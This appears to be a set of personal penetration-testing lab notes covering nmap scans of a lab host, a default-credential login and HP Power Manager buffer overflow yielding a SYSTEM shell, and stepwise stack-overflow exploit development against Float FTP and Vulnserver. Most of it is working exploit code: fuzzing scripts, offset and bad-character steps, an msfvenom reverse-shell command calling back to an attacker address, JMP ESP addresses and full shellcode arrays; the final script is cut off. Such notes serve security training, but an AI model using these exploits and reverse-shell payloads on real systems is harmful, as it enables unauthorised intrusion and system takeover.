10443/tcp open http CoreHTTP httpd 0.5.3.1
MAC Address: 00:50:56:B8:D5:6A (VMware)



This is the port that is open to exploit




10.11.1.230 -Kevin
Saturday, May 26, 2018
12:36 PM
Nmap scan shows the port 80 being open on the Windows 7 OS

## Page 461

PORT STATE SERVICE VERSION
80/tcp open http         GoAhead WebServer
| http-methods:
|_ Supported Methods: GET HEAD
|_http-server-header: GoAhead-Webs
| http-title: HP Power Manager
|_Requested resource was http://10.11.1.230/index.asp
135/tcp open msrpc        Microsoft Windows RPC
139/tcp open netbios-ssn Microsoft Windows netbios-ssn
445/tcp open microsoft-ds Windows 7 Ultimate N 7600 microsoft-ds
(workgroup: WORKGROUP)
3389/tcp open tcpwrapped
| ssl-cert: Subject: commonName=kevin
| Issuer: commonName=kevin
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha1WithRSAEncryption
| Not valid before: 2018-05-25T11:07:20
| Not valid after: 2018-11-24T11:07:20
| MD5: a935 f470 d281 59a8 e2d7 8d48 37a3 73b4
|_SHA-1: afe0 61df 0fb3 5ade 9fbd c1ee 6e77 cf06 2964 7685
|_ssl-date: 2018-05-26T11:09:04+00:00; -2m17s from scanner time.
49152/tcp open msrpc        Microsoft Windows RPC
49153/tcp open msrpc        Microsoft Windows RPC
49154/tcp open msrpc        Microsoft Windows RPC
49155/tcp open msrpc        Microsoft Windows RPC
49158/tcp open msrpc        Microsoft Windows RPC
49160/tcp open msrpc        Microsoft Windows RPC
MAC Address: 00:50:56:B8:63:FF (VMware)
No exact OS matches for host (If you know what OS is running on it, see
https://nmap.org/submit/ ).
TCP/IP fingerprint:
OS:SCAN(V=7.50%E=4%D=5/26%OT=80%CT=1%CU=44638%PV=Y%DS=1%DC=
D%G=Y%M=005056%T
OS:M=5B0940E8%P=i686-pc-linux-
gnu)SEQ(SP=106%GCD=1%ISR=109%TI=I%TS=7)OPS(O1
OS:=M529NW8ST11%O2=M529NW8ST11%O3=M529NW8NNT11%O4=M529N
W8ST11%O5=M529NW8ST1

## Page 462

OS:1%O6=M529ST11)WIN(W1=2000%W2=2000%W3=2000%W4=2000%W5=2
000%W6=2000)ECN(R=
OS:Y%DF=Y%T=80%W=2000%O=M529NW8NNS%CC=N%Q=)T1(R=Y%DF=Y%T=
80%S=O%A=S+%F=AS%R
OS:D=0%Q=)T2(R=N)T3(R=N)T4(R=N)T5(R=Y%DF=Y%T=80%W=0%S=Z%A=S+%F
=AR%O=%RD=0%Q
OS:=)T6(R=N)T7(R=N)U1(R=Y%DF=N%T=80%IPL=164%UN=0%RIPL=G%RID=G%
RIPCK=G%RUCK=
OS:G%RUD=G)IE(R=Y%DFI=N%T=80%CD=Z)

Uptime guess: 0.002 days (since Sat May 26 07:08:09 2018)
Network Distance: 1 hop
TCP Sequence Prediction: Difficulty=262 (Good luck!)
IP ID Sequence Generation: Incremental
Service Info: Host: KEVIN; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: mean: -2m17s, deviation: 0s, median: -2m17s
| nbstat: NetBIOS name: KEVIN, NetBIOS user: <unknown>, NetBIOS MAC:
00:50:56:b8:63:ff (VMware)
| Names:
| KEVIN<20>          Flags: <unique><active>
| KEVIN<00>          Flags: <unique><active>
| WORKGROUP<00>            Flags: <group><active>
|_ WORKGROUP<1e>            Flags: <group><active>
| smb-os-discovery:
| OS: Windows 7 Ultimate N 7600 (Windows 7 Ultimate N 6.1)
| OS CPE: cpe:/o:microsoft:windows_7::-
| Computer name: kevin
| NetBIOS computer name: KEVIN\x00
| Workgroup: WORKGROUP\x00
|_ System time: 2018-05-26T04:09:05-07:00
| smb-security-mode:
| account_used: guest
| authentication_level: user
| challenge_response: supported
|_ message_signing: disabled (dangerous, but default)
|_smbv2-enabled: Server supports SMBv2 protocol

TRACEROUTE

## Page 463

HOP RTT   ADDRESS
1 102.79 ms 10.11.1.230


The login web page had HR Manager on v 4.2 with the default password of "
admin , admin" enabled me to login




After some research I was able to detect an exploit for the HR power manager
which is a buffer overflow attacking the "formexportdatalogs"
Below you can see the bufferover flow was tweaked in order for it to work .

## Page 464

The exploit work as intended and I was able to get a reverse shell back, the
user privilege was nt authroity\system as root

Below you can see the proof and the network-secret.txt

## Page 465

We can see that this machine can be used to access the I.T network as it
currently has the correct routes in place

## Page 466

//proof .txt

## Page 467

perable program or batch file.

C:\Users\Administrator\Desktop>type network-secret.txt
type network-secret.txt
7eab8563146f16140c769072580cbcb3
C:\Users\Administrator\Desktop>

C:\Users\Administrator\Desktop>type proof.txt
type proof.txt
23f593ad681e37456293e932fd4275d8

C:\Users\Administrator\Desktop>

C:\Users\Administrator\Desktop>whoami
whoami
nt authority\system

C:\Users\Administrator\Desktop>hostname
hostname
kevin

C:\Users\Administrator\Desktop>ipconfig
ipconfig

Windows IP Configuration




Float ftp free
Saturday, June 2, 2018
1:48 PM


The below skeleton was used to fuzz the ftp user name :

#!/usr/bin/python
import socket
import sys

junk='A' * 1000

## Page 468

s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
connect = s.connect(('192.168.110.138',21))
s.recv(1024)
s.send('USER '+junk+'\r\n')
s.recv(1024)
s.send('PASS anonymous\r\n')
s.recv(1024)
s.send('QUIT\r\n')
s.close


//application crashes we inspect the EIP and the ESP and its all A

We then use pattern_create

/usr/share/metasploit-framework/tools/exploit/pattern_create.rb -l 1000
Aa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7Aa8Aa9Ab0Ab1Ab2Ab3Ab4Ab5Ab6Ab7Ab8Ab9
Ac0Ac1Ac2Ac3Ac4Ac5Ac6Ac7Ac8Ac9Ad0Ad1Ad2Ad3Ad4Ad5Ad6Ad7Ad8Ad9A
e0Ae1Ae2Ae3Ae4Ae5Ae6Ae7Ae8Ae9Af0Af1Af2Af3Af4Af5Af6Af7Af8Af9Ag0Ag
1Ag2Ag3Ag4Ag5Ag6Ag7Ag8Ag9Ah0Ah1Ah2Ah3Ah4Ah5Ah6Ah7Ah8Ah9Ai0Ai1
Ai2Ai3Ai4Ai5Ai6Ai7Ai8Ai9Aj0Aj1Aj2Aj3Aj4Aj5Aj6Aj7Aj8Aj9Ak0Ak1Ak2Ak3Ak4A
k5Ak6Ak7Ak8Ak9Al0Al1Al2Al3Al4Al5Al6Al7Al8Al9Am0Am1Am2Am3Am4Am5A
m6Am7Am8Am9An0An1An2An3An4An5An6An7An8An9Ao0Ao1Ao2Ao3Ao4A
o5Ao6Ao7Ao8Ao9Ap0Ap1Ap2Ap3Ap4Ap5Ap6Ap7Ap8Ap9Aq0Aq1Aq2Aq3Aq4A
q5Aq6Aq7Aq8Aq9Ar0Ar1Ar2Ar3Ar4Ar5Ar6Ar7Ar8Ar9As0As1As2As3As4As5As6
As7As8As9At0At1At2At3At4At5At6At7At8At9Au0Au1Au2Au3Au4Au5Au6Au7A
u8Au9Av0Av1Av2Av3Av4Av5Av6Av7Av8Av9Aw0Aw1Aw2Aw3Aw4Aw5Aw6Aw
7Aw8Aw9Ax0Ax1Ax2Ax3Ax4Ax5Ax6Ax7Ax8Ax9Ay0Ay1Ay2Ay3Ay4Ay5Ay6Ay7A
y8Ay9Az0Az1Az2Az3Az4Az5Az6Az7Az8Az9Ba0Ba1Ba2Ba3Ba4Ba5Ba6Ba7Ba8Ba
9Bb0Bb1Bb2Bb3Bb4Bb5Bb6Bb7Bb8Bb9Bc0Bc1Bc2Bc3Bc4Bc5Bc6Bc7Bc8Bc9Bd
0Bd1Bd2Bd3Bd4Bd5Bd6Bd7Bd8Bd9Be0Be1Be2Be3Be4Be5Be6Be7Be8Be9Bf0B
f1Bf2Bf3Bf4Bf5Bf6Bf7Bf8Bf9Bg0Bg1Bg2Bg3Bg4Bg5Bg6Bg7Bg8Bg9Bh0Bh1Bh2B

//apply it to the fuzz script

#!/usr/bin/python
import socket
import sys

## Page 469

junk='Aa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7Aa8Aa9Ab0Ab1Ab2Ab3Ab4Ab5Ab6Ab7Ab
8Ab9Ac0Ac1Ac2Ac3Ac4Ac5Ac6Ac7Ac8Ac9Ad0Ad1Ad2Ad3Ad4Ad5Ad6Ad7Ad8
Ad9Ae0Ae1Ae2Ae3Ae4Ae5Ae6Ae7Ae8Ae9Af0Af1Af2Af3Af4Af5Af6Af7Af8Af9A
g0Ag1Ag2Ag3Ag4Ag5Ag6Ag7Ag8Ag9Ah0Ah1Ah2Ah3Ah4Ah5Ah6Ah7Ah8Ah9Ai
0Ai1Ai2Ai3Ai4Ai5Ai6Ai7Ai8Ai9Aj0Aj1Aj2Aj3Aj4Aj5Aj6Aj7Aj8Aj9Ak0Ak1Ak2Ak3
Ak4Ak5Ak6Ak7Ak8Ak9Al0Al1Al2Al3Al4Al5Al6Al7Al8Al9Am0Am1Am2Am3Am4
Am5Am6Am7Am8Am9An0An1An2An3An4An5An6An7An8An9Ao0Ao1Ao2Ao3
Ao4Ao5Ao6Ao7Ao8Ao9Ap0Ap1Ap2Ap3Ap4Ap5Ap6Ap7Ap8Ap9Aq0Aq1Aq2Aq3
Aq4Aq5Aq6Aq7Aq8Aq9Ar0Ar1Ar2Ar3Ar4Ar5Ar6Ar7Ar8Ar9As0As1As2As3As4A
s5As6As7As8As9At0At1At2At3At4At5At6At7At8At9Au0Au1Au2Au3Au4Au5Au
6Au7Au8Au9Av0Av1Av2Av3Av4Av5Av6Av7Av8Av9Aw0Aw1Aw2Aw3Aw4Aw5A
w6Aw7Aw8Aw9Ax0Ax1Ax2Ax3Ax4Ax5Ax6Ax7Ax8Ax9Ay0Ay1Ay2Ay3Ay4Ay5Ay
6Ay7Ay8Ay9Az0Az1Az2Az3Az4Az5Az6Az7Az8Az9Ba0Ba1Ba2Ba3Ba4Ba5Ba6Ba7
Ba8Ba9Bb0Bb1Bb2Bb3Bb4Bb5Bb6Bb7Bb8Bb9Bc0Bc1Bc2Bc3Bc4Bc5Bc6Bc7Bc8
Bc9Bd0Bd1Bd2Bd3Bd4Bd5Bd6Bd7Bd8Bd9Be0Be1Be2Be3Be4Be5Be6Be7Be8Be
9Bf0Bf1Bf2Bf3Bf4Bf5Bf6Bf7Bf8Bf9Bg0Bg1Bg2Bg3Bg4Bg5Bg6Bg7Bg8Bg9Bh0Bh
1Bh2B'

s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
connect = s.connect(('192.168.110.138',21))
s.recv(1024)
s.send('USER '+junk+'\r\n')
s.recv(1024)
s.send('PASS anonymous\r\n')
s.recv(1024)
s.send('QUIT\r\n')
s.close


//we then use the EIP offset against the pattern_offset to get the exact bytes
before the EIP

/usr/share/metasploit-framework/tools/exploit/pattern_offset.rb -q
37684136
//it works perfect coz it over writes it with B and then 400 bytes of C
//inspect the ESP and EIP


#!/usr/bin/python
import socket

## Page 470

import sys

junk='A' * 230 + 'b' * 4 + 'c' * 400

s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
connect = s.connect(('192.168.110.138',21))
s.recv(1024)
s.send('USER '+junk+'\r\n')
s.recv(1024)
s.send('PASS anonymous\r\n')
s.recv(1024)
s.send('QUIT\r\n')
s.close


//we then need to detect the bad characters so we put the below and then
delete any bad characters based on the results of the ESP if it skipped
anything


#!/usr/bin/python
import socket
import sys

badchar = (
"\x01\x02\x03\x04\x05\x06\x07\x08\x09\x0b\x0e\x0f\x10"
"\x11\x12\x13\x14\x15\x16\x17\x18\x19\x1a\x1b\x1c\x1d\x1e\x1f\x20"
"\x21\x22\x23\x24\x25\x26\x27\x28\x29\x2a\x2b\x2c\x2d\x2e\x2f\x30"
"\x31\x32\x33\x34\x35\x36\x37\x38\x39\x3a\x3b\x3c\x3d\x3e\x3f\x40"
"\x41\x42\x43\x44\x45\x46\x47\x48\x49\x4a\x4b\x4c\x4d\x4e\x4f\x50"
"\x51\x52\x53\x54\x55\x56\x57\x58\x59\x5a\x5b\x5c\x5d\x5e\x5f\x60"
"\x61\x62\x63\x64\x65\x66\x67\x68\x69\x6a\x6b\x6c\x6d\x6e\x6f\x70"
"\x71\x72\x73\x74\x75\x76\x77\x78\x79\x7a\x7b\x7c\x7d\x7e\x7f\x80"
"\x81\x82\x83\x84\x85\x86\x87\x88\x89\x8a\x8b\x8c\x8d\x8e\x8f\x90"
"\x91\x92\x93\x94\x95\x96\x97\x98\x99\x9a\x9b\x9c\x9d\x9e\x9f\xa0"
"\xa1\xa2\xa3\xa4\xa5\xa6\xa7\xa8\xa9\xaa\xab\xac\xad\xae\xaf\xb0"
"\xb1\xb2\xb3\xb4\xb5\xb6\xb7\xb8\xb9\xba\xbb\xbc\xbd\xbe\xbf\xc0"
"\xc1\xc2\xc3\xc4\xc5\xc6\xc7\xc8\xc9\xca\xcb\xcc\xcd\xce\xcf\xd0"
"\xd1\xd2\xd3\xd4\xd5\xd6\xd7\xd8\xd9\xda\xdb\xdc\xdd\xde\xdf\xe0"
"\xe1\xe2\xe3\xe4\xe5\xe6\xe7\xe8\xe9\xea\xeb\xec\xed\xee\xef\xf0"

## Page 471

"\xf1\xf2\xf3\xf4\xf5\xf6\xf7\xf8\xf9\xfa\xfb\xfc\xfd\xfe\xff" )

junk='A' * 230 + 'b' * 4 + badchar

#junk='A' * 230 + 'b' * 4 + 'c' * 400

s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
connect = s.connect(('192.168.110.138',21))
s.recv(1024)
s.send('USER '+junk+'\r\n')
s.recv(1024)
s.send('PASS anonymous\r\n')
s.recv(1024)
s.send('QUIT\r\n')
s.close

Bad characters : "\xd7\x30\x9d\x7c"


Make the shellcode :

msfvenom -p windows/shell_reverse_tcp LHOST=192.168.110.134 LPORT=443
EXITFUNC=thread -f c –e x86/shikata_ga_nai -b "x0a\x0c\x00\x0a\x0d"

//Mona to find JMP ESP for the EIP to jump too

Try this for searching for the jmp esp:

!mona jmp -r esp
!mona jmp -r esp –cpb '\x00\x0a\x0d ->

When you click on it if it points you too JMP ESP then we are good
Copy the value of JMP ESP
C9D30D7 FFE4            JMP ESP

## Page 472

//The use of the value of the JMP ESP is converted to little endian then used
instead of the B (EIP) pointer. Then add the shellcode to it and also add about
20 bytes of padding ( "\x90" * 20 )



#!/usr/bin/python
import socket
import sys
shellcode = (

## Page 473

"\xd9\xc5\xbd\xde\x50\x9b\x1c\xd9\x74\x24\xf4\x5b\x31\xc9\xb1"
"\x52\x31\x6b\x17\x83\xeb\xfc\x03\xb5\x43\x79\xe9\xb5\x8c\xff"
"\x12\x45\x4d\x60\x9a\xa0\x7c\xa0\xf8\xa1\x2f\x10\x8a\xe7\xc3"
"\xdb\xde\x13\x57\xa9\xf6\x14\xd0\x04\x21\x1b\xe1\x35\x11\x3a"
"\x61\x44\x46\x9c\x58\x87\x9b\xdd\x9d\xfa\x56\x8f\x76\x70\xc4"
"\x3f\xf2\xcc\xd5\xb4\x48\xc0\x5d\x29\x18\xe3\x4c\xfc\x12\xba"
"\x4e\xff\xf7\xb6\xc6\xe7\x14\xf2\x91\x9c\xef\x88\x23\x74\x3e"
"\x70\x8f\xb9\x8e\x83\xd1\xfe\x29\x7c\xa4\xf6\x49\x01\xbf\xcd"
"\x30\xdd\x4a\xd5\x93\x96\xed\x31\x25\x7a\x6b\xb2\x29\x37\xff"
"\x9c\x2d\xc6\x2c\x97\x4a\x43\xd3\x77\xdb\x17\xf0\x53\x87\xcc"
"\x99\xc2\x6d\xa2\xa6\x14\xce\x1b\x03\x5f\xe3\x48\x3e\x02\x6c"
"\xbc\x73\xbc\x6c\xaa\x04\xcf\x5e\x75\xbf\x47\xd3\xfe\x19\x90"
"\x14\xd5\xde\x0e\xeb\xd6\x1e\x07\x28\x82\x4e\x3f\x99\xab\x04"
"\xbf\x26\x7e\x8a\xef\x88\xd1\x6b\x5f\x69\x82\x03\xb5\x66\xfd"
"\x34\xb6\xac\x96\xdf\x4d\x27\x59\xb7\x23\x31\x31\xca\xbb\x3c"
"\x79\x43\x5d\x54\x6d\x02\xf6\xc1\x14\x0f\x8c\x70\xd8\x85\xe9"
"\xb3\x52\x2a\x0e\x7d\x93\x47\x1c\xea\x53\x12\x7e\xbd\x6c\x88"
"\x16\x21\xfe\x57\xe6\x2c\xe3\xcf\xb1\x79\xd5\x19\x57\x94\x4c"
"\xb0\x45\x65\x08\xfb\xcd\xb2\xe9\x02\xcc\x37\x55\x21\xde\x81"
"\x56\x6d\x8a\x5d\x01\x3b\x64\x18\xfb\x8d\xde\xf2\x50\x44\xb6"
"\x83\x9a\x57\xc0\x8b\xf6\x21\x2c\x3d\xaf\x77\x53\xf2\x27\x70"
"\x2c\xee\xd7\x7f\xe7\xaa\xf8\x9d\x2d\xc7\x90\x3b\xa4\x6a\xfd"
"\xbb\x13\xa8\xf8\x3f\x91\x51\xff\x20\xd0\x54\xbb\xe6\x09\x25"
"\xd4\x82\x2d\x9a\xd5\x86")

#junk='A' * 230 + 'b' * 4 + badchar

junk='A' * 230 + '\xd7\x30\x9d\x7c' + "\x90" * 20 + shellcode

s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
connect = s.connect(('192.168.110.138',21))
s.recv(1024)a
s.send('USER '+junk+'\r\n')
s.recv(1024)
s.send('PASS anonymous\r\n')
s.recv(1024)
s.send('QUIT\r\n')
s.close

## Page 474

Cessaer FTP
Saturday, June 2, 2018
2:40 PM




Vuln server
Saturday, June 2, 2018
6:14 PM


#!/usr/bin/python

import socket
import os
import sys

host="192.168.110.138"
port=9999

buffer = "TRUN /.:/" + "A" * 4000

expl = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
expl.connect((host, port))
expl.send(buffer)
expl.close()
#!/usr/bin/python

import socket
import os
import sys

host="192.168.110.138"
port=9999

junk =
'Aa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7Aa8Aa9Ab0Ab1Ab2Ab3Ab4Ab5Ab6Ab7Ab8Ab9
Ac0Ac1Ac2Ac3Ac4Ac5Ac6Ac7Ac8Ac9Ad0Ad1Ad2Ad3Ad4Ad5Ad6Ad7Ad8Ad9A
e0Ae1Ae2Ae3Ae4Ae5Ae6Ae7Ae8Ae9Af0Af1Af2Af3Af4Af5Af6Af7Af8Af9Ag0Ag
1Ag2Ag3Ag4Ag5Ag6Ag7Ag8Ag9Ah0Ah1Ah2Ah3Ah4Ah5Ah6Ah7Ah8Ah9Ai0Ai1

## Page 475

Ai2Ai3Ai4Ai5Ai6Ai7Ai8Ai9Aj0Aj1Aj2Aj3Aj4Aj5Aj6Aj7Aj8Aj9Ak0Ak1Ak2Ak3Ak4A
k5Ak6Ak7Ak8Ak9Al0Al1Al2Al3Al4Al5Al6Al7Al8Al9Am0Am1Am2Am3Am4Am5A
m6Am7Am8Am9An0An1An2An3An4An5An6An7An8An9Ao0Ao1Ao2Ao3Ao4A
o5Ao6Ao7Ao8Ao9Ap0Ap1Ap2Ap3Ap4Ap5Ap6Ap7Ap8Ap9Aq0Aq1Aq2Aq3Aq4A
q5Aq6Aq7Aq8Aq9Ar0Ar1Ar2Ar3Ar4Ar5Ar6Ar7Ar8Ar9As0As1As2As3As4As5As6
As7As8As9At0At1At2At3At4At5At6At7At8At9Au0Au1Au2Au3Au4Au5Au6Au7A
u8Au9Av0Av1Av2Av3Av4Av5Av6Av7Av8Av9Aw0Aw1Aw2Aw3Aw4Aw5Aw6Aw
7Aw8Aw9Ax0Ax1Ax2Ax3Ax4Ax5Ax6Ax7Ax8Ax9Ay0Ay1Ay2Ay3Ay4Ay5Ay6Ay7A
y8Ay9Az0Az1Az2Az3Az4Az5Az6Az7Az8Az9Ba0Ba1Ba2Ba3Ba4Ba5Ba6Ba7Ba8Ba
9Bb0Bb1Bb2Bb3Bb4Bb5Bb6Bb7Bb8Bb9Bc0Bc1Bc2Bc3Bc4Bc5Bc6Bc7Bc8Bc9Bd
0Bd1Bd2Bd3Bd4Bd5Bd6Bd7Bd8Bd9Be0Be1Be2Be3Be4Be5Be6Be7Be8Be9Bf0B
f1Bf2Bf3Bf4Bf5Bf6Bf7Bf8Bf9Bg0Bg1Bg2Bg3Bg4Bg5Bg6Bg7Bg8Bg9Bh0Bh1Bh2B
h3Bh4Bh5Bh6Bh7Bh8Bh9Bi0Bi1Bi2Bi3Bi4Bi5Bi6Bi7Bi8Bi9Bj0Bj1Bj2Bj3Bj4Bj5Bj
6Bj7Bj8Bj9Bk0Bk1Bk2Bk3Bk4Bk5Bk6Bk7Bk8Bk9Bl0Bl1Bl2Bl3Bl4Bl5Bl6Bl7Bl8Bl9
Bm0Bm1Bm2Bm3Bm4Bm5Bm6Bm7Bm8Bm9Bn0Bn1Bn2Bn3Bn4Bn5Bn6Bn7Bn
8Bn9Bo0Bo1Bo2Bo3Bo4Bo5Bo6Bo7Bo8Bo9Bp0Bp1Bp2Bp3Bp4Bp5Bp6Bp7Bp8
Bp9Bq0Bq1Bq2Bq3Bq4Bq5Bq6Bq7Bq8Bq9Br0Br1Br2Br3Br4Br5Br6Br7Br8Br9B
s0Bs1Bs2Bs3Bs4Bs5Bs6Bs7Bs8Bs9Bt0Bt1Bt2Bt3Bt4Bt5Bt6Bt7Bt8Bt9Bu0Bu1Bu
2Bu3Bu4Bu5Bu6Bu7Bu8Bu9Bv0Bv1Bv2Bv3Bv4Bv5Bv6Bv7Bv8Bv9Bw0Bw1Bw2
Bw3Bw4Bw5Bw6Bw7Bw8Bw9Bx0Bx1Bx2Bx3Bx4Bx5Bx6Bx7Bx8Bx9By0By1By2
By3By4By5By6By7By8By9Bz0Bz1Bz2Bz3Bz4Bz5Bz6Bz7Bz8Bz9Ca0Ca1Ca2Ca3Ca
4Ca5Ca6Ca7Ca8Ca9Cb0Cb1Cb2Cb3Cb4Cb5Cb6Cb7Cb8Cb9Cc0Cc1Cc2Cc3Cc4Cc
5Cc6Cc7Cc8Cc9Cd0Cd1Cd2Cd3Cd4Cd5Cd6Cd7Cd8Cd9Ce0Ce1Ce2Ce3Ce4Ce5C
e6Ce7Ce8Ce9Cf0Cf1Cf2Cf3Cf4Cf5Cf6Cf7Cf8Cf9Cg0Cg1Cg2Cg3Cg4Cg5Cg6Cg7Cg
8Cg9Ch0Ch1Ch2Ch3Ch4Ch5Ch6Ch7Ch8Ch9Ci0Ci1Ci2Ci3Ci4Ci5Ci6Ci7Ci8Ci9Cj0C
j1Cj2Cj3Cj4Cj5Cj6Cj7Cj8Cj9Ck0Ck1Ck2Ck3Ck4Ck5Ck6Ck7Ck8Ck9Cl0Cl1Cl2Cl3Cl
4Cl5Cl6Cl7Cl8Cl9Cm0Cm1Cm2Cm3Cm4Cm5Cm6Cm7Cm8Cm9Cn0Cn1Cn2Cn3C
n4Cn5Cn6Cn7Cn8Cn9Co0Co1Co2Co3Co4Co5Co6Co7Co8Co9Cp0Cp1Cp2Cp3Cp
4Cp5Cp6Cp7Cp8Cp9Cq0Cq1Cq2Cq3Cq4Cq5Cq6Cq7Cq8Cq9Cr0Cr1Cr2Cr3Cr4Cr
5Cr6Cr7Cr8Cr9Cs0Cs1Cs2Cs3Cs4Cs5Cs6Cs7Cs8Cs9Ct0Ct1Ct2Ct3Ct4Ct5Ct6Ct7C
t8Ct9Cu0Cu1Cu2Cu3Cu4Cu5Cu6Cu7Cu8Cu9Cv0Cv1Cv2Cv3Cv4Cv5Cv6Cv7Cv8C
v9Cw0Cw1Cw2Cw3Cw4Cw5Cw6Cw7Cw8Cw9Cx0Cx1Cx2Cx3Cx4Cx5Cx6Cx7Cx8
Cx9Cy0Cy1Cy2Cy3Cy4Cy5Cy6Cy7Cy8Cy9Cz0Cz1Cz2Cz3Cz4Cz5Cz6Cz7Cz8Cz9Da
0Da1Da2Da3Da4Da5Da6Da7Da8Da9Db0Db1Db2Db3Db4Db5Db6Db7Db8Db9D
c0Dc1Dc2Dc3Dc4Dc5Dc6Dc7Dc8Dc9Dd0Dd1Dd2Dd3Dd4Dd5Dd6Dd7Dd8Dd9D
e0De1De2De3De4De5De6De7De8De9Df0Df1Df2Df3Df4Df5Df6Df7Df8Df9Dg0D
g1Dg2Dg3Dg4Dg5Dg6Dg7Dg8Dg9Dh0Dh1Dh2Dh3Dh4Dh5Dh6Dh7Dh8Dh9Di0D
i1Di2Di3Di4Di5Di6Di7Di8Di9Dj0Dj1Dj2Dj3Dj4Dj5Dj6Dj7Dj8Dj9Dk0Dk1Dk2Dk3D
k4Dk5Dk6Dk7Dk8Dk9Dl0Dl1Dl2Dl3Dl4Dl5Dl6Dl7Dl8Dl9Dm0Dm1Dm2Dm3Dm4
Dm5Dm6Dm7Dm8Dm9Dn0Dn1Dn2Dn3Dn4Dn5Dn6Dn7Dn8Dn9Do0Do1Do2Do

## Page 476

3Do4Do5Do6Do7Do8Do9Dp0Dp1Dp2Dp3Dp4Dp5Dp6Dp7Dp8Dp9Dq0Dq1Dq2
Dq3Dq4Dq5Dq6Dq7Dq8Dq9Dr0Dr1Dr2Dr3Dr4Dr5Dr6Dr7Dr8Dr9Ds0Ds1Ds2Ds
3Ds4Ds5Ds6Ds7Ds8Ds9Dt0Dt1Dt2Dt3Dt4Dt5Dt6Dt7Dt8Dt9Du0Du1Du2Du3Du
4Du5Du6Du7Du8Du9Dv0Dv1Dv2Dv3Dv4Dv5Dv6Dv7Dv8Dv9Dw0Dw1Dw2Dw3
Dw4Dw5Dw6Dw7Dw8Dw9Dx0Dx1Dx2Dx3Dx4Dx5Dx6Dx7Dx8Dx9Dy0Dy1Dy2D
y3Dy4Dy5Dy6Dy7Dy8Dy9Dz0Dz1Dz2Dz3Dz4Dz5Dz6Dz7Dz8Dz9Ea0Ea1Ea2Ea3E
a4Ea5Ea6Ea7Ea8Ea9Eb0Eb1Eb2Eb3Eb4Eb5Eb6Eb7Eb8Eb9Ec0Ec1Ec2Ec3Ec4Ec5
Ec6Ec7Ec8Ec9Ed0Ed1Ed2Ed3Ed4Ed5Ed6Ed7Ed8Ed9Ee0Ee1Ee2Ee3Ee4Ee5Ee6E
e7Ee8Ee9Ef0Ef1Ef2Ef3Ef4Ef5Ef6Ef7Ef8Ef9Eg0Eg1Eg2Eg3Eg4Eg5Eg6Eg7Eg8Eg9E
h0Eh1Eh2Eh3Eh4Eh5Eh6Eh7Eh8Eh9Ei0Ei1Ei2Ei3Ei4Ei5Ei6Ei7Ei8Ei9Ej0Ej1Ej2Ej3
Ej4Ej5Ej6Ej7Ej8Ej9Ek0Ek1Ek2Ek3Ek4Ek5Ek6Ek7Ek8Ek9El0El1El2El3El4El5El6El7E
l8El9Em0Em1Em2Em3Em4Em5Em6Em7Em8Em9En0En1En2En3En4En5En6En7
En8En9Eo0Eo1Eo2Eo3Eo4Eo5Eo6Eo7Eo8Eo9Ep0Ep1Ep2Ep3Ep4Ep5Ep6Ep7Ep8
Ep9Eq0Eq1Eq2Eq3Eq4Eq5Eq6Eq7Eq8Eq9Er0Er1Er2Er3Er4Er5Er6Er7Er8Er9Es0E
s1Es2Es3Es4Es5Es6Es7Es8Es9Et0Et1Et2Et3Et4Et5Et6Et7Et8Et9Eu0Eu1Eu2Eu3E
u4Eu5Eu6Eu7Eu8Eu9Ev0Ev1Ev2Ev3Ev4Ev5Ev6Ev7Ev8Ev9Ew0Ew1Ew2Ew3Ew4E
w5Ew6Ew7Ew8Ew9Ex0Ex1Ex2Ex3Ex4Ex5Ex6Ex7Ex8Ex9Ey0Ey1Ey2Ey3Ey4Ey5Ey
6Ey7Ey8Ey9Ez0Ez1Ez2Ez3Ez4Ez5Ez6Ez7Ez8Ez9Fa0Fa1Fa2Fa3Fa4Fa5Fa6Fa7Fa8F
a9Fb0Fb1Fb2Fb3Fb4Fb5Fb6Fb7Fb8Fb9Fc0Fc1Fc2Fc3Fc4Fc5Fc6Fc7Fc8Fc9Fd0F
d1Fd2F'

buffer = "TRUN /.:/" + "junk"

expl = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
expl.connect((host, port))
expl.send(buffer)
expl.close()

EIP 386F4337

/usr/share/metasploit-framework/tools/exploit/pattern_offset.rb -q 386F4337


root@kali:~/buffer/vulnserver# /usr/share/metasploit-
framework/tools/exploit/pattern_offset.rb -q 386F4337
[*] Exact match at offset 2003
root@kali:~/buffer/vulnserver#

## Page 477

//so the EIP is over writte n by B so we now control the B and the offset is
2003


buffer = "TRUN /.:/" + "A" * 2003 + "B" * 4 + "C" * 1993

expl = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
expl.connect((host, port))
expl.send(buffer)
expl.close()

199


there is no bad characters but only "0x00"



//mona time : !mona jmp -r esp
// !mona jmp -r esp –cpb '\x00\x0a\x0d     -- > will provide us jmp with the bad
charc

625011AF FFE4           JMP ESP


"\xaf\x11\x50\x62"

!mona jmp -r esp –cpb '\x00\x0a\x0d


#!/usr/bin/python

import socket
import os
import sys

host="192.168.110.138"
port=9999

shellcode = (

## Page 478

"\xb8\xc7\x3a\x1c\x87\xd9\xc5\xd9\x74\x24\xf4\x5b\x2b\xc9\xb1"
"\x52\x31\x43\x12\x03\x43\x12\x83\x2c\xc6\xfe\x72\x4e\xdf\x7d"
"\x7c\xae\x20\xe2\xf4\x4b\x11\x22\x62\x18\x02\x92\xe0\x4c\xaf"
"\x59\xa4\x64\x24\x2f\x61\x8b\x8d\x9a\x57\xa2\x0e\xb6\xa4\xa5"
"\x8c\xc5\xf8\x05\xac\x05\x0d\x44\xe9\x78\xfc\x14\xa2\xf7\x53"
"\x88\xc7\x42\x68\x23\x9b\x43\xe8\xd0\x6c\x65\xd9\x47\xe6\x3c"
"\xf9\x66\x2b\x35\xb0\x70\x28\x70\x0a\x0b\x9a\x0e\x8d\xdd\xd2"
"\xef\x22\x20\xdb\x1d\x3a\x65\xdc\xfd\x49\x9f\x1e\x83\x49\x64"
